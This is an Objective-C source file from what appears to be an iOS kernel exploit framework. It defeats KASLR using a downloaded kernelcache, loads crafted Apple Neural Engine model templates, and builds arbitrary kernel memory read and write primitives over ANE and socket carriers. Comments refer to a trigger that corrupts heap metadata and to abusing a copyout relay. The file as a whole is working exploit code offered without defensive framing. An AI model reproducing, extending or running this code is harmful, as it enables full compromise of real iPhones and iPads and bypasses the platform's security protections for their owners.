#import "krw_internal.h"

#import "kaslr_slide.h"
#import "grabkernel.h"

#import <CommonCrypto/CommonDigest.h>
#import <limits.h>
#import <sys/sysctl.h>
#import <string.h>

static NSString *const KRWErrorDomain = @"com.0xjohnny.krw";

static const unsigned kKASLRDisclosureTimeoutSeconds = 60;
static const NSTimeInterval kActivationQuiesceTimeout = 180.0;

static NSString *SHA256(NSData *data) {
    if (!data || data.length > UINT32_MAX) return @"";
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(data.bytes, (CC_LONG)data.length, digest);
    NSMutableString *hex = [NSMutableString stringWithCapacity:64];
    for (NSUInteger i = 0; i < sizeof(digest); ++i) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString *SysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return nil;
    const uint8_t *bytes = data.bytes;
    while (size && bytes[size - 1] == 0) --size;
    return [[NSString alloc] initWithBytes:bytes length:size
                                  encoding:NSUTF8StringEncoding];
}

static BOOL ValidSlideFields(const KRWTarget *target,
                             uint64_t slide,
                             uint64_t base) {
    if (!target) return NO;
    uint64_t expectedBase = 0;
    return !__builtin_add_overflow(target->staticKernelBase, slide,
                                   &expectedBase) &&
        slide && slide < 0x100000000ULL && !(slide & 0x3fff) &&
        base == expectedBase;
}

@interface KRWContext (PrimitiveDispatch)
- (BOOL)aneReadAtAddress:(uint64_t)address
                  output:(void *)output
                    size:(size_t)size
                   error:(NSError **)error;
- (BOOL)aneWriteAtAddress:(uint64_t)address
                   input:(const void *)input
                    size:(size_t)size
                   error:(NSError **)error;
- (BOOL)socketCarrierReadAtAddress:(uint64_t)address
                           output:(void *)output
                             size:(size_t)size
                            error:(NSError **)error;
- (BOOL)socketCarrierWriteAtAddress:(uint64_t)address
                              input:(const void *)input
                               size:(size_t)size
                              error:(NSError **)error;
@end

static BOOL KRWANEDirectRead(KRWContext *context, uint64_t address,
                             void *output, size_t size, NSError **error) {
    return [context aneReadAtAddress:address output:output size:size
                               error:error];
}

static BOOL KRWANEDirectWrite(KRWContext *context, uint64_t address,
                              const void *input, size_t size,
                              NSError **error) {
    return [context aneWriteAtAddress:address input:input size:size
                                error:error];
}

static BOOL KRWSocketRead(KRWContext *context, uint64_t address,
                          void *output, size_t size, NSError **error) {
    return [context socketCarrierReadAtAddress:address output:output
                                          size:size error:error];
}

static BOOL KRWSocketWrite(KRWContext *context, uint64_t address,
                           const void *input, size_t size, NSError **error) {
    return [context socketCarrierWriteAtAddress:address input:input
                                           size:size error:error];
}

@interface KRWContext ()
@property(nonatomic, readwrite) uint64_t slide;
@property(nonatomic, readwrite) uint64_t runtimeKernelBase;
@property(nonatomic, readwrite) uint64_t scratchAddress;
@property(nonatomic, readwrite, getter=isReady) BOOL ready;
@property(nonatomic, readwrite, copy) NSString *lastError;
@end

@implementation KRWContext

#pragma mark - Lifecycle and target

- (instancetype)initWithLogger:(krw_log_block_t _Nullable)logger {
    self = [super init];
    if (self) {
        _logger = [logger copy];
        [self resetSocketCarrierState];
        _transport = [KRWTransport new];
        _lastError = @"";
    }
    return self;
}

- (BOOL)isPrimitiveActive {
    if (!self.ready || !_primitives.read || !_primitives.write) return NO;
    return ![self supportsStableSocketCarrier] ||
        [self isStableSocketCarrierActive];
}

- (void)selectRuntimePrimitives {
    if ([self isStableSocketCarrierActive]) {
        _primitives = (KRWPrimitivePair){
            .read = KRWSocketRead,
            .write = KRWSocketWrite,
        };
    } else {
        _primitives = (KRWPrimitivePair){
            .read = KRWANEDirectRead,
            .write = KRWANEDirectWrite,
        };
    }
}

- (uint64_t)reversibleScratchBase {
    uint64_t base = 0;
    uint64_t scratchEnd = 0;
    uint64_t reservedEnd = 0;
    if (_target.hwxCPUSubtype == 0 || self.scratchAddress == 0 ||
        __builtin_add_overflow(self.scratchAddress,
                               KRWReversibleScratchOffset, &base) ||
        __builtin_add_overflow(self.scratchAddress,
                               _target.scratchSize, &scratchEnd) ||
        __builtin_add_overflow(base, KRWReversibleScratchSpan, &reservedEnd) ||
        reservedEnd > scratchEnd ||
        KRWReadEnvelopeOffset + sizeof(uint64_t) >
            KRWReversibleScratchOffset ||
        KRWReversibleScratchOffset + KRWReversibleScratchSpan >
            KRWExactBindSentinelVectorOffset) {
        return 0;
    }
    return base;
}

- (NSURL *)documentsURL {
    return [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        firstObject];
}

- (NSURL *)kernelcacheCacheURLForMachine:(NSString *)machine
                                    build:(NSString *)build {
    NSURL *caches = [[[NSFileManager defaultManager]
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask]
        firstObject];
    NSURL *directory = [caches URLByAppendingPathComponent:@"Kernelcaches"
                                               isDirectory:YES];
    [[NSFileManager defaultManager] createDirectoryAtURL:directory
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    NSString *name = [NSString stringWithFormat:@"kernelcache.%@-%@.im4p",
        machine, build];
    return [directory URLByAppendingPathComponent:name];
}

- (NSString *)bundledKernelcachePathForMachine:(NSString *)machine
                                          build:(NSString *)build {
    NSArray<NSString *> *names = @[
        [NSString stringWithFormat:@"kernelcache.%@-%@", machine, build],
        [NSString stringWithFormat:@"kernelcache.%@-%@",
            machine.lowercaseString, build],
        @"kernelcache",
    ];
    for (NSString *name in names) {
        NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
        if (path.length) return path;
    }
    return nil;
}

- (BOOL)downloadKernelcacheToURL:(NSURL *)url
                         machine:(NSString *)machine
                           build:(NSString *)build {
    NSString *board = SysctlString("hw.target");
    if (!board.length) {
        [self emit:@"KASLR kernelcache download unavailable: hw.target is hidden"];
        return NO;
    }
    NSString *os = [machine.lowercaseString hasPrefix:@"ipad"] ?
        @"iPadOS" : @"iOS";
    [self emit:[NSString stringWithFormat:
        @"KASLR downloading exact %@/%@ kernelcache (board=%@)",
        machine, build, board]];
    [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
    BOOL downloaded = grab_kernelcache_for(os, build, machine, board, url.path);
    NSNumber *size = nil;
    [url getResourceValue:&size forKey:NSURLFileSizeKey error:nil];
    if (!downloaded || size.unsignedLongLongValue < (1ULL << 20)) {
        [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
        [self emit:@"KASLR kernelcache download failed"];
        return NO;
    }
    [url setResourceValue:@YES forKey:NSURLIsExcludedFromBackupKey error:nil];
    [self emit:[NSString stringWithFormat:
        @"KASLR kernelcache downloaded (%llu bytes)",
        size.unsignedLongLongValue]];
    return YES;
}

- (void)emit:(NSString *)line {
    if (_logger) _logger(line ?: @"");
}

- (BOOL)fail:(NSString *)message code:(NSInteger)code error:(NSError **)error {
    self.lastError = message ?: @"unknown failure";
    if (error) {
        *error = [NSError errorWithDomain:KRWErrorDomain code:code
            userInfo:@{NSLocalizedDescriptionKey: self.lastError}];
    }
    return NO;
}

- (NSData *)templateNamed:(NSString *)name
                    length:(NSUInteger)length
                       sha:(NSString *)expectedSHA
                     error:(NSError **)error {
    // Standalone builds keep templates in the app bundle. An embedded library
    // can keep them beside its own binary. Check that bundle first, then use
    // the app bundle so neither layout needs a build-specific code path.
    NSURL *url = [[NSBundle bundleForClass:self.class]
        URLForResource:name withExtension:@"hwx"];
    if (!url) url = [NSBundle.mainBundle URLForResource:name withExtension:@"hwx"];
    NSData *data = url ? [NSData dataWithContentsOfURL:url] : nil;
    if (!data || data.length != length || ![SHA256(data) isEqualToString:expectedSHA]) {
        [self fail:[NSString stringWithFormat:@"template %@ identity mismatch", name]
              code:10 error:error];
        return nil;
    }
    uint32_t sourceSubtype = KRWRead32(data, 8);
    if (KRWRead32(data, 0) != 0xbeefface || KRWRead32(data, 4) != 0x80 ||
        !_target.hwxCPUSubtype || !sourceSubtype) {
        [self fail:[NSString stringWithFormat:@"template %@ header mismatch", name]
              code:10 error:error];
        return nil;
    }
    if (sourceSubtype != _target.hwxCPUSubtype) {
        NSMutableData *retargeted = [data mutableCopy];
        if (!KRWWrite32(retargeted, 8, _target.hwxCPUSubtype)) {
            [self fail:[NSString stringWithFormat:
                @"template %@ architecture retarget failed", name]
                  code:10 error:error];
            return nil;
        }
        data = retargeted;
    }
    return data;
}

- (BOOL)loadTemplates:(NSError **)error {
    if (_target.hwxCPUSubtype == 0) {
        return [self fail:@"runtime target is not resolved"
                         code:10 error:error];
    }
    BOOL nativeRead =
        _target.readCarrierKind == KRWReadCarrierNative;
    if (_readTemplate && _writeTemplate && _exactWriteTemplate &&
        _zeroTemplate && _zeroMapLayoutReady &&
        _maximumWriteLayoutReady && _exactWriteLayoutReady &&
        ((nativeRead && _nativeReadLayoutReady) ||
         (!nativeRead && _genericReadLayoutReady))) return YES;
    _readTemplate = [self templateNamed:@(_target.readTemplate)
                                 length:_target.readTemplateSize
                                    sha:@(_target.readTemplateSHA256)
                                  error:error];
    if (!_readTemplate) return NO;
    _writeTemplate = [self templateNamed:@(_target.writeTemplate)
                                  length:_target.writeTemplateSize
                                     sha:@(_target.writeTemplateSHA256)
                                   error:error];
    if (!_writeTemplate) return NO;
    // Reuse one 80 KiB write-model buffer. Repeated allocation can enter
    // libmalloc after the trigger has damaged heap metadata and abort the app.
    // The transport finishes writing the buffer before this method returns,
    // so the next operation can safely reuse it.
    if (_writeModelScratch == nil) {
        _writeModelScratch = [_writeTemplate mutableCopy];
        if (_writeModelScratch == nil) {
            return [self fail:@"write model scratch allocation failed"
                         code:26 error:error];
        }
    }
    _exactWriteTemplate = [self templateNamed:@(_target.exactWriteTemplate)
                                       length:_target.exactWriteTemplateSize
                                          sha:@(_target.exactWriteTemplateSHA256)
                                        error:error];
    if (!_exactWriteTemplate) return NO;
    _zeroTemplate = [self templateNamed:@(_target.zeroTemplate)
                                 length:_target.zeroTemplateSize
                                    sha:@(_target.zeroTemplateSHA256)
                                  error:error];
    if (!_zeroTemplate) return NO;
    NSString *layoutError = nil;
    if (!KRWHWXResolveMaximumWriteLayout(
            _writeTemplate, &_maximumWriteLayout, &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"maximum-write HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _maximumWriteLayoutReady = YES;
    layoutError = nil;
    if (!KRWHWXResolveExactWriteLayout(
            _exactWriteTemplate, &_exactWriteLayout, &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"exact-write HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _exactWriteLayoutReady = YES;
    layoutError = nil;
    if (nativeRead) {
        const uint32_t requiredPlanes[KRWHWXNativeReadMapCount] = {
            _target.readSinkLowPlane, 251,
            _target.readSinkHighPlane, 252,
        };
        if (!KRWHWXResolveNativeReadLayout(
                _readTemplate, requiredPlanes, &_nativeReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"native read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _nativeReadLayoutReady = YES;
        memset(&_genericReadLayout, 0, sizeof(_genericReadLayout));
        _genericReadLayoutReady = NO;
    } else {
        memset(&_nativeReadLayout, 0, sizeof(_nativeReadLayout));
        _nativeReadLayoutReady = NO;
        const uint32_t requiredPlanes[KRWHWXGenericReadPlaneCount] = {
            _target.readSinkLowPlane, _target.readSinkHighPlane,
            251, 252,
        };
        if (!KRWHWXResolveGenericReadLayout(
                _readTemplate, requiredPlanes, &_genericReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"generic read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _genericReadLayoutReady = YES;
    }
    layoutError = nil;
    if (!KRWHWXResolveZeroMapLayout(
            _zeroTemplate, _target.zeroMapCount, &_zeroMapLayout,
            &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"zero HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _zeroMapLayoutReady = YES;
    [self emit:@"KRW model templates verified"];
    return YES;
}

- (BOOL)initializeWithError:(NSError **)error {
    if (self.ready) return YES;
    NSString *machine = SysctlString("hw.machine") ?: @"";
    NSString *build = SysctlString("kern.osversion") ?: @"";
    if (!machine.length || !build.length) {
        return [self fail:@"could not identify the running machine and build"
                         code:11 error:error];
    }
    uint32_t hwxCPUSubtype = 0;
    NSString *subtypeError = nil;
    if (!KRWReadANECPUSubtype(&hwxCPUSubtype, &subtypeError)) {
        return [self fail:subtypeError ?: @"could not read the ANE CPU subtype"
                         code:11 error:error];
    }

    const unsigned timeoutSeconds = kKASLRDisclosureTimeoutSeconds;
    NSString *kernelcachePath =
        [self bundledKernelcachePathForMachine:machine build:build];
    BOOL bundled = kernelcachePath.length != 0;
    NSURL *cacheURL = [self kernelcacheCacheURLForMachine:machine build:build];
    BOOL preexistingCache = !bundled &&
        [NSFileManager.defaultManager fileExistsAtPath:cacheURL.path];
    if (bundled) [self emit:@"KASLR using bundled exact-build kernelcache"];

    KSLideStatus status = KSLideStatusError;
    KSLideResult result = {0};
    NSString *writableDirectory = self.documentsURL.path;
    for (NSUInteger attempt = 0; attempt < 2; ++attempt) {
        if (!bundled) {
            if (![NSFileManager.defaultManager fileExistsAtPath:cacheURL.path] &&
                ![self downloadKernelcacheToURL:cacheURL
                                        machine:machine build:build]) {
                return [self fail:@"could not download the exact-build kernelcache"
                                 code:12 error:error];
            }
            kernelcachePath = cacheURL.path;
            [self emit:preexistingCache ?
                @"KASLR using cached exact-build kernelcache" :
                @"KASLR exact-build kernelcache ready"];
        }

        [self emit:[NSString stringWithFormat:
            @"KASLR disclosure and target derivation starting "
             "(timeout=%u seconds)", timeoutSeconds]];
        status = kslide_resolve(kernelcachePath.fileSystemRepresentation,
            writableDirectory.fileSystemRepresentation, timeoutSeconds,
            NULL, NULL, &result);
        if (status != KSLideStatusKernelcacheUnavailable || bundled ||
            !preexistingCache || attempt != 0) break;

        [self emit:@"KASLR cached kernelcache rejected; downloading a fresh copy"];
        [NSFileManager.defaultManager removeItemAtURL:cacheURL error:nil];
        preexistingCache = NO;
    }

    if (status != KSLideStatusPass) {
        return [self fail:[NSString stringWithFormat:
            @"KASLR disclosure did not pass: %s", kslide_last_reason()]
                         code:12 error:error];
    }

    uint64_t slide = result.slide;
    uint64_t base = result.runtimeKernelBase;
    NSString *targetError = nil;
    if (!KRWTargetConfigure(&result.kernelLayout, hwxCPUSubtype,
                            &_target, &targetError)) {
        return [self fail:[NSString stringWithFormat:
            @"kernelcache target derivation failed: %@",
            targetError ?: @"unknown derived target failure"]
                         code:13 error:error];
    }
    if (result.staticKernelBase != _target.staticKernelBase ||
        !ValidSlideFields(&_target, slide, base)) {
        return [self fail:@"KASLR fields disagree with the derived target"
                         code:13 error:error];
    }
    self.slide = slide;
    self.runtimeKernelBase = base;
    [self emit:@"KASLR resolved; preparing kernel access"];
    [self emit:[NSString stringWithFormat:
        @"KRW target derived: ANE subtype %u (%@/%@)",
        hwxCPUSubtype, machine, build]];
    if (![self loadTemplates:error]) return NO;

    uint64_t scratch = 0;
    uint64_t staticScratchEnd = 0;
    if (__builtin_add_overflow(_target.scratchBase, slide, &scratch) ||
        __builtin_add_overflow(_target.scratchBase, _target.scratchSize,
                               &staticScratchEnd) ||
        !KRWIsCanonicalKernelAddress(scratch) || _target.scratchSize < 0x3000) {
        return [self fail:@"scratch address overflow" code:14 error:error];
    }
    uint64_t staticTop = _target.staticKernelBase + _target.imageSize;
    if (_target.traceRingBase < _target.staticKernelBase ||
        _target.traceRingBase + 0x18000 > staticTop ||
        _target.scratchBase < _target.staticKernelBase ||
        staticScratchEnd > staticTop) {
        return [self fail:@"derived kernel addresses exceed measured BootKC"
                         code:15 error:error];
    }

    NSError *transportError = nil;
    if (![_transport startForTarget:&_target error:&transportError]) {
        return [self fail:transportError.localizedDescription
                         code:16 error:error];
    }
    [self emit:@"KRW ANE transport ready"];
    self.slide = slide;
    self.runtimeKernelBase = base;
    self.scratchAddress = scratch;
    self.ready = YES;
    const BOOL isH12 = _target.hwxCPUSubtype == 3;
    const BOOL usesComposedExact = _target.transientZeroWrite;
    if (usesComposedExact && !isH12) {
        // These plans use a validated zero carrier followed by the
        // unsigned-max carrier. They do not need the direct exact-write graph.
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = NO;
    } else {
        // The socket route needs this 82-field graph before its first read.
        // Publish those ordered writes once before carrier activation.
        [self emit:@"KRW preparing persistent carrier state"];
        if (![self prepareExactWriteScratchWithError:error]) {
            self.ready = NO;
            return NO;
        }
    }
    return YES;
}

#pragma mark - Primitive selection

- (BOOL)activatePrimitiveWithError:(NSError **)error {
    if (_primitives.read && _primitives.write) return YES;
    if (!self.ready) {
        return [self fail:@"primitive activation requires completed initialization"
                         code:99 error:error];
    }

    if (![self supportsStableSocketCarrier]) {
        [self selectRuntimePrimitives];
        [self emit:@"KRW carrier selected: ANE"];
        return YES;
    }

    NSError *carrierError = nil;
    if (![self openStableSocketCarrierWithError:&carrierError]) {
        if (error) *error = carrierError;
        return NO;
    }
    if (![self quiesceTransportWithTimeout:kActivationQuiesceTimeout
                                     error:&carrierError]) {
        NSError *closeError = nil;
        [self closeStableSocketCarrierWithError:&closeError];
        return [self fail:[NSString stringWithFormat:
            @"ANE stop failed: %@; socket cleanup: %@",
            carrierError.localizedDescription ?: @"unknown",
            closeError.localizedDescription ?: @"complete"]
                         code:99 error:error];
    }
    [self markStableSocketCarrierANEStopped];
    if (![self isStableSocketCarrierActive]) {
        return [self fail:@"socket primitive did not become active"
                         code:99 error:error];
    }
    [self selectRuntimePrimitives];
    [self emit:@"KRW carrier selected: socket"];
    return YES;
}

#pragma mark - Selected buffer dispatch

- (BOOL)aneReadAtAddress:(uint64_t)address
                    output:(void *)output
                      size:(size_t)size
                     error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t end = 0;
    if (!output || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !KRWIsCanonicalKernelAddress(end)) {
        return [self fail:@"ANE read received an invalid kernel range"
                         code:63 error:error];
    }

    // Compose arbitrary buffers from the fixed HOST_VM_INFO64 copyout relay.
    // Each 8-byte read restores the relay before returning. The caller's
    // target is never modified.
    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining != 0) {
        uint64_t wordAddress = cursor & ~7ULL;
        uint64_t word = 0;
        if (![self aneRead64AtAddress:wordAddress value:&word error:error]) {
            return NO;
        }
        size_t wordOffset = (size_t)(cursor - wordAddress);
        size_t available = sizeof(word) - wordOffset;
        size_t amount = remaining < available ? remaining : available;
        memcpy(destination, (const uint8_t *)&word + wordOffset, amount);
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)aneWriteAtAddress:(uint64_t)address
                      input:(const void *)input
                       size:(size_t)size
                      error:(NSError **)error {
    if (size == 0) return YES;
    uint64_t last = 0;
    if (!input || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !KRWIsCanonicalKernelAddress(last)) {
        return [self fail:@"ANE write received an invalid kernel range"
                         code:71 error:error];
    }

    // Snapshot every aligned 8-byte word touched by the request and merge only
    // the caller's bytes. An 8-byte store cannot cross a 16 KiB page boundary.
    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"ANE write shadow is too large" code:73 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    uint64_t *originalWords = original.mutableBytes;
    uint64_t *desiredWords = desired.mutableBytes;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self aneRead64AtAddress:wordAddress
                             value:&originalWords[index]
                             error:error]) {
            return NO;
        }
        desiredWords[index] = originalWords[index];
    }
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (desiredWords[index] == originalWords[index]) continue;
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        [attempted addIndex:index];
        if (![self write64ExactAtAddress:wordAddress
                                   value:desiredWords[index]
                                   error:&operationError]) {
            operationOK = NO;
            break;
        }
        uint64_t observed = 0;
        if (![self aneRead64AtAddress:wordAddress value:&observed
                             error:&operationError] ||
            observed != desiredWords[index]) {
            if (!operationError) {
                operationError = [NSError errorWithDomain:KRWErrorDomain
                    code:74 userInfo:@{NSLocalizedDescriptionKey:
                        @"exact 8-byte verification mismatch"}];
            }
            operationOK = NO;
            break;
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            BOOL issued = [self write64ExactAtAddress:wordAddress
                                                value:originalWords[index]
                                                error:&oneError];
            uint64_t observed = 0;
            BOOL verified = issued &&
                [self aneRead64AtAddress:wordAddress value:&observed
                                error:&oneError] &&
                observed == originalWords[index];
            if (!verified) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        return [self fail:[NSString stringWithFormat:
            @"ANE write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:75 error:error];
    }
    return YES;
}

- (BOOL)readAtAddress:(uint64_t)address
               output:(void *)output
                 size:(size_t)size
                error:(NSError **)error {
    if (!_primitives.read) {
        return [self fail:@"kernel read requested before activation"
                         code:99 error:error];
    }
    return _primitives.read(self, address, output, size, error);
}

- (BOOL)writeAtAddress:(uint64_t)address
                 input:(const void *)input
                  size:(size_t)size
                 error:(NSError **)error {
    if (!_primitives.write) {
        return [self fail:@"kernel write requested before activation"
                         code:99 error:error];
    }
    return _primitives.write(self, address, input, size, error);
}

- (BOOL)quiesceTransportWithTimeout:(NSTimeInterval)timeout
                              error:(NSError **)error {
    return [_transport drainPendingUnloadsWithTimeout:timeout error:error];
}

- (BOOL)endBulkSessionIfActiveWithError:(NSError **)error {
    // Socket setup and the demo can temporarily redirect the cache. Restore
    // both pointers before ANE stops or any carrier-owned resources close.
    return !_bulk.active || [self endBulkReadSessionWithError:error];
}

- (BOOL)teardownWithError:(NSError **)error {
    if (![self endBulkSessionIfActiveWithError:error]) return NO;
    if (_socket.active &&
        ![self closeStableSocketCarrierWithError:error]) return NO;
    _primitives = (KRWPrimitivePair){0};
    return YES;
}

@end
